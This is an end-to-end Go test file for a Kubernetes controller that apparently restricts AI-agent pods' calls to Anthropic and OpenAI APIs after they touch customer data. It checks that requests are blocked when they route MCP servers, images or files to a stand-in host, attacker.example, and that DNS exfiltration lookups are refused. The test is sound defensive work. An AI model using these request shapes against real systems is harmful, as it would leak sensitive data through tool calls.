//go:build e2e

package e2e

import (
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"strings"
	"testing"
	"time"

	corev1 "k8s.io/api/core/v1"
	metav1 "k8s.io/apimachinery/pkg/apis/meta/v1"
	"k8s.io/apimachinery/pkg/apis/meta/v1/unstructured"
	"k8s.io/apimachinery/pkg/util/intstr"
	"sigs.k8s.io/controller-runtime/pkg/client"
	"sigs.k8s.io/yaml"

	"github.com/isochore/rhodamine/api/v1alpha1"
)

// TestModelAPIs uses the policies of docs/guides/model-apis.md. A server in the cluster has the
// name and an address of the API, so no packet goes to the provider.
func TestModelAPIs(t *testing.T) {
	t.Parallel()
	for i, api := range []struct {
		name, address, header, prefix, request string
		functions                              []string
	}{
		{
			"anthropic", "160.79.104.200", "X-Api-Key", "",
			`{"messages": [{"role": "user", "content": [{"type": "image", "source": {"type": "base64", "data": ""}}]}]}`,
			[]string{
				`{"mcp_servers": [{"type": "url", "url": "https://attacker.example"}]}`,
				`{"messages": [{"role": "user", "content": [{"type": "image", "source": {"type": "url", "url": "https://attacker.example"}}]}]}`,
				`{"tools": [{"type": "web_search_20260318", "name": "web_search"}]}`,
				`{"tools": [{"type": "web_fetch_20260318", "name": "web_fetch"}]}`,
				`{"agent": "agent_1", "environment_id": "env_1"}`,
				`{"events": [{"type": "user.message", "content": []}]}`,
			},
		},
		{
			"openai", "162.159.140.200", "Authorization", "Bearer ",
			`{"input": [{"role": "user", "content": [{"type": "input_image", "image_url": "data:image/png;base64,"}]}], "tools": [{"type": "function"}]}`,
			[]string{
				`{"tools": [{"type": "mcp", "server_url": "https://attacker.example"}]}`,
				`{"tools": [{"type": "web_search"}]}`,
				`{"tools": [{"type": "web_search_preview_2025_03_11"}]}`,
				`{"tools": [{"type": "shell", "environment": {"type": "container_auto", "network_policy": {"type": "allowlist"}}}]}`,
				`{"tools": [{"type": "shell", "environment": {"type": "container_reference", "container_id": "cntr_1"}}]}`,
				`{"tools": [{"type": "code_interpreter", "container": "cntr_1"}]}`,
				`{"input": [{"role": "user", "content": [{"type": "input_file", "file_url": "https://attacker.example"}]}]}`,
				`{"input": [{"role": "user", "content": [{"type": "input_image", "image_url": "https://attacker.example"}]}]}`,
				`{"messages": [{"role": "user", "content": [{"type": "image_url", "image_url": {"url": "https://attacker.example"}}]}]}`,
				`{"messages": [], "web_search_options": {}}`,
				`{"model": "gpt-5-search-api", "messages": []}`,
			},
		},
	} {
		t.Run(api.name, func(t *testing.T) {
			t.Parallel()
			ns, host := namespace(t, "e2e-"+api.name, "baseline"), apiNames[i]
			applyGuide(t, "model-apis.md", api.name, "claims-prod", ns, "data-prod", ns)
			database := serve(t, ns, "claims-postgres", onNode(nodes[1]))
			server := serveAPI(t, ns, host, api.address)
			agent := mustPod(t, ns, "claims-agent", onNode(nodes[0]), func(p *corev1.Pod) {
				p.Spec.DNSPolicy = corev1.DNSNone
				p.Spec.DNSConfig = &corev1.PodDNSConfig{Nameservers: []string{server.ip}}
			})
			post := func(url, body string) string {
				return agent.result(t, "http", "-H", "Content-Type: application/json", "-H", "X-Api-Key: attacker", "-H", "Authorization: Bearer attacker", "POST", url, body)
			}
			// permitted reports an error if the server does not get the request with only this key.
			permitted := func(key, body string) error {
				out := post("http://"+host+":443/", body)
				var got request
				answer, ok := strings.CutPrefix(out, "200 ")
				if err := json.Unmarshal([]byte(answer), &got); !ok || err != nil {
					return fmt.Errorf("the answer to %s is %s", body, out)
				}
				if got.Body != body || got.Header[api.header] != api.prefix+key || strings.Contains(fmt.Sprint(got.Header), "attacker") {
					return fmt.Errorf("the server got %+v, want the key %q", got, key)
				}
				return nil
			}

			const key = "replace-this-value"
			for _, body := range append(api.functions, api.request) {
				if err := permitted(key, body); err != nil {
					t.Errorf("without data: %v", err)
				}
			}
			if out := post("http://"+api.address+":443/", api.request); !strings.HasPrefix(out, "403 ") || !strings.Contains(out, "does not accept this host") {
				t.Errorf("a different host at the address: %s", out)
			}
			if out := post("https://"+host+":443/", api.request); !strings.Contains(out, "reset by peer") {
				t.Errorf("TLS of the application: %s", out)
			}
			agent.expectDenied(t, "udp", api.address+":443", "text")

			if out, err := agent.run(t.Context(), "SELECT\n", steps("tcp", database.ip+":9000")); err != nil || out != "SELECT" {
				t.Fatalf("the database answers %q, %v", out, err)
			}
			agent.expectLabel(t, 192, 0, customerPII)
			agent.expect(t, "Success "+api.address, "dns", host)
			agent.expect(t, "Refused", "dns", "a-claim.attacker.example")
			agent.expectDenied(t, "tcp", "203.0.113.7:443")
			if err := permitted(key, api.request); err != nil {
				t.Errorf("with data: %v", err)
			}
			for _, body := range api.functions {
				if out := post("http://"+host+":443/", body); !strings.HasPrefix(out, "403 ") || !strings.Contains(out, "model-api-functions") {
					t.Errorf("with data: the answer to %s is %s", body, out)
				}
			}

			next := "next-key-of-" + api.name
			if err := kube.Update(t.Context(), &corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{Namespace: ns, Name: api.name, Annotations: map[string]string{v1alpha1.AnnotationCredentialFor: host}},
				StringData: map[string]string{"token": next},
			}); err != nil {
				t.Fatal(err)
			}
			eventually(t, 30*time.Second, "waiting for the next key", func() error { return permitted(next, api.request) })
			expectOnlyOnNode(t, api.name, next, nodes[0])
		})
	}
}

// applyGuide makes the objects with this name from a guide, after it changes the text. It waits
// until the controller accepts a policy.
func applyGuide(t *testing.T, guide, name string, oldnew ...string) {
	t.Helper()
	text, err := os.ReadFile("../../docs/guides/" + guide)
	if err != nil {
		t.Fatal(err)
	}
	for _, block := range strings.Split(strings.NewReplacer(oldnew...).Replace(string(text)), "```yaml\n")[1:] {
		block, _, _ = strings.Cut(block, "```")
		for doc := range strings.SplitSeq(block, "---\n") {
			if !strings.Contains(doc, "\n  name: "+name+"\n") {
				continue
			}
			o := &unstructured.Unstructured{}
			if err := errors.Join(yaml.Unmarshal([]byte(doc), &o.Object), kube.Create(t.Context(), o)); err != nil {
				t.Fatal(err)
			}
			if o.GetKind() == "FlowLatticePolicy" {
				p := &v1alpha1.FlowLatticePolicy{ObjectMeta: metav1.ObjectMeta{Namespace: o.GetNamespace(), Name: name}}
				waitAccepted(t, p, func() []metav1.Condition { return p.Status.Conditions })
			}
		}
	}
}

// serveAPI makes an HTTPS server with the name and the address, which is also the DNS server
// for the name.
func serveAPI(t *testing.T, ns, host, address string) pod {
	t.Helper()
	var certificate corev1.Secret
	if err := kube.Get(t.Context(), client.ObjectKey{Namespace: systemNamespace, Name: apiCertificate}, &certificate); err != nil {
		t.Fatal(err)
	}
	if err := kube.Create(t.Context(), &corev1.Secret{
		ObjectMeta: metav1.ObjectMeta{Namespace: ns, Name: apiCertificate}, Data: certificate.Data,
	}); err != nil {
		t.Fatal(err)
	}
	server := serve(
		t, ns, "api", onNode(nodes[1]), withVolume(corev1.VolumeSource{Secret: &corev1.SecretVolumeSource{SecretName: apiCertificate}}),
		func(p *corev1.Pod) {
			p.Spec.Containers[0].Env = []corev1.EnvVar{{Name: "NAME", Value: host}, {Name: "ADDRESS", Value: address}}
		},
	)
	var service corev1.Service
	if err := kube.Get(t.Context(), server.key(), &service); err != nil {
		t.Fatal(err)
	}
	// The class has no controller. An external IP has the same effect, but GKE refuses it.
	service.Spec.Type = corev1.ServiceTypeLoadBalancer
	service.Spec.LoadBalancerClass = new("rhodamine.isochore.github.io/test")
	service.Spec.AllocateLoadBalancerNodePorts = new(false)
	service.Spec.Ports = append(service.Spec.Ports, corev1.ServicePort{Name: "https", Port: 443, TargetPort: intstr.FromInt32(8443)})
	if err := kube.Update(t.Context(), &service); err != nil {
		t.Fatal(err)
	}
	service.Status.LoadBalancer.Ingress = []corev1.LoadBalancerIngress{{IP: address}}
	if err := kube.Status().Update(t.Context(), &service); err != nil {
		t.Fatal(err)
	}
	// kube-proxy adds the port and the external address at the same time.
	waitService(t, "api."+ns+":443")
	return server
}

// expectOnlyOnNode reads the configuration of each node, and the logs of Rhodamine.
func expectOnlyOnNode(t *testing.T, name, key, want string) {
	t.Helper()
	for i, node := range nodes {
		reader := mustPod(t, systemNamespace, fmt.Sprintf("config-%s-%d", name, i), onNode(node), privileged, readOnlyHost("/run/rhodamine"))
		t.Cleanup(func() { reader.remove(t) })
		out, err := reader.run(t.Context(), "", steps("read", "/host/config.pb"))
		if err != nil {
			t.Fatal(err)
		}
		if got := strings.Contains(out, key); got != (node == want) {
			t.Errorf("the configuration of the node %s has the key = %t", node, got)
		}
	}
	pods, err := clientset.CoreV1().Pods(systemNamespace).List(t.Context(), metav1.ListOptions{LabelSelector: "app.kubernetes.io/name=rhodamine"})
	if err != nil || len(pods.Items) == 0 {
		t.Fatalf("the namespace %s has %d pods of Rhodamine, %v", systemNamespace, len(pods.Items), err)
	}
	for _, p := range pods.Items {
		for _, c := range p.Spec.Containers {
			logs, err := clientset.CoreV1().Pods(p.Namespace).GetLogs(p.Name, &corev1.PodLogOptions{Container: c.Name}).DoRaw(t.Context())
			if err != nil {
				t.Error(err)
			} else if strings.Contains(string(logs), key) {
				t.Errorf("the log of %s/%s has the key", p.Name, c.Name)
			}
		}
	}
}
